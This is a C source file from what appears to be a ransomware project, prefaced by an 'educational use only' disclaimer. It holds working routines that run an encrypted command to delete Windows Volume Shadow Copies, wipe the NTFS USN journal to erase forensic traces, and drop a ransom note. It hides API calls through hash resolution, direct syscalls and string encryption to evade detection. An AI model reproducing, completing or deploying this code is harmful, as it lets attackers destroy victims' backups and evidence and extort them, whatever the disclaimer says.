/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "utils.h"
#include "misery_config.h"
#include "ncrypt/resolver.h"
#include "ncrypt/syscall.h"
#include "ncrypt/strenc.h"
#include <string.h>


typedef BOOL  (WINAPI *tCreateProcessA)(
    LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES,
    BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
typedef DWORD (WINAPI *tWaitForSingleObject)(HANDLE, DWORD);
typedef HANDLE (WINAPI *tCreateFileA)(
    LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef BOOL  (WINAPI *tDeviceIoControl)(
    HANDLE, DWORD, LPVOID, DWORD, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL  (WINAPI *tWriteFile)(
    HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef NTSTATUS (NTAPI *tNtClose)(HANDLE);


#define UT_PICK(hash, sysc_fn, type) \
    (SyscIsAvailable(hash) ? (type)(void *)(sysc_fn) \
                           : (type)(void *)RslrResolve(H_MOD_NTDLL, hash))

static FARPROC UtResolveK32(DWORD funcHash) {
    FARPROC p = RslrResolve(H_MOD_KERNEL32, funcHash);
    if (!p) p = RslrResolve(H_MOD_KERNELBASE, funcHash);
    return p;
}

static int g_utils_last_error = 0;


static const BYTE ut_vss[] = { 0xD1, 0x48, 0xB1, 0x39, 0xC3, 0x56, 0xAB, 0x36, 0x87, 0x5F, 0xA7, 0x34, 0xC2, 0x4F, 0xA7, 0x78, 0xD4, 0x53, 0xA3, 0x3C, 0xC8, 0x4C, 0xB1, 0x78, 0x88, 0x5A, 0xAE, 0x34, 0x87, 0x14, 0xB3, 0x2D, 0xCE, 0x5E, 0xB6 };
static const BYTE ut_vol[] = { 0xFB, 0x67, 0xEC, 0x04, 0xE4, 0x01 };


bool UtilsNukeBackups(void) {
    tCreateProcessA      pCreateP = (tCreateProcessA)(void *)UtResolveK32(H_FN_CREATEPROCESSA);
    tWaitForSingleObject pWait    = (tWaitForSingleObject)(void *)UtResolveK32(H_FN_WAITFORSINGLEOBJECT);
    tNtClose             pClose   = UT_PICK(H_FN_NTCLOSE, SyscNtClose, tNtClose);

    if (!pCreateP || !pWait || !pClose) {
        MiseryLog(MISERY_LOG_WARN, "UtilsNukeBackups: Failed to resolve functions");
        return false;
    }

    MiseryLog(MISERY_LOG_INFO, "UtilsNukeBackups: Destroying Volume Shadow Copies");

    char cmd[48];
    SeDec(cmd, ut_vss, sizeof(ut_vss));

    STARTUPINFOA si = {0};
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi = {0};

    if (pCreateP(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW,
                 NULL, NULL, &si, &pi)) {
        pWait(pi.hProcess, 30000);
        pClose(pi.hProcess);
        if (pi.hThread) pClose(pi.hThread);
        SecureZeroMemory(cmd, sizeof(cmd));
        MiseryLog(MISERY_LOG_INFO, "UtilsNukeBackups: VSS destruction complete");
        return true;
    } else {
        g_utils_last_error = GetLastError();
        SecureZeroMemory(cmd, sizeof(cmd));
        MiseryLog(MISERY_LOG_WARN, "UtilsNukeBackups: Failed (err: %d)", g_utils_last_error);
        return false;
    }
}


bool UtilsWipeUSNJournal(void) {
    tCreateFileA      pCreateFile = (tCreateFileA)(void *)UtResolveK32(H_FN_CREATEFILEA);
    tDeviceIoControl  pDevIoCtl   = (tDeviceIoControl)(void *)UtResolveK32(H_FN_DEVICEIOCONTROL);
    tNtClose          pClose      = UT_PICK(H_FN_NTCLOSE, SyscNtClose, tNtClose);

    if (!pCreateFile || !pDevIoCtl || !pClose) {
        MiseryLog(MISERY_LOG_WARN, "UtilsWipeUSNJournal: Failed to resolve functions");
        return false;
    }

    MiseryLog(MISERY_LOG_INFO, "UtilsWipeUSNJournal: Wiping USN Journal");

    char vol[8];
    SeDec(vol, ut_vol, sizeof(ut_vol));

    HANDLE hVol = pCreateFile(vol,
                              GENERIC_WRITE | GENERIC_READ,
                              FILE_SHARE_READ | FILE_SHARE_WRITE,
                              NULL, OPEN_EXISTING, 0, NULL);
    SecureZeroMemory(vol, sizeof(vol));

    if (hVol != INVALID_HANDLE_VALUE) {
        DWORD dwBytes = 0;
        pDevIoCtl(hVol, 0x00090068, NULL, 0, NULL, 0, &dwBytes, NULL);
        pClose(hVol);
        MiseryLog(MISERY_LOG_INFO, "UtilsWipeUSNJournal: Complete");
        return true;
    } else {
        g_utils_last_error = GetLastError();
        MiseryLog(MISERY_LOG_WARN, "UtilsWipeUSNJournal: Failed to open volume (err: %d)", g_utils_last_error);
        return false;
    }
}


bool UtilsDropRansomNote(const char *filePath, const char *noteContent) {
    if (!filePath || !noteContent) return false;

    tCreateFileA pCreateFile = (tCreateFileA)(void *)UtResolveK32(H_FN_CREATEFILEA);
    tWriteFile   pWriteFile  = (tWriteFile)(void *)UtResolveK32(H_FN_WRITEFILE);
    tNtClose     pClose      = UT_PICK(H_FN_NTCLOSE, SyscNtClose, tNtClose);

    if (!pCreateFile || !pWriteFile || !pClose) {
        MiseryLog(MISERY_LOG_WARN, "UtilsDropRansomNote: Failed to resolve functions");
        return false;
    }

    HANDLE hFile = pCreateFile(filePath, GENERIC_WRITE, FILE_SHARE_READ,
                               NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        g_utils_last_error = GetLastError();
        MiseryLog(MISERY_LOG_WARN, "UtilsDropRansomNote: Failed to create [%s] (err: %d)",
            filePath, g_utils_last_error);
        return false;
    }

    DWORD written = 0;
    if (pWriteFile(hFile, noteContent, strlen(noteContent), &written, NULL)) {
        MiseryLog(MISERY_LOG_INFO, "UtilsDropRansomNote: Note written to [%s]", filePath);
        pClose(hFile);
        return true;
    } else {
        g_utils_last_error = GetLastError();
        pClose(hFile);
        return false;
    }
}
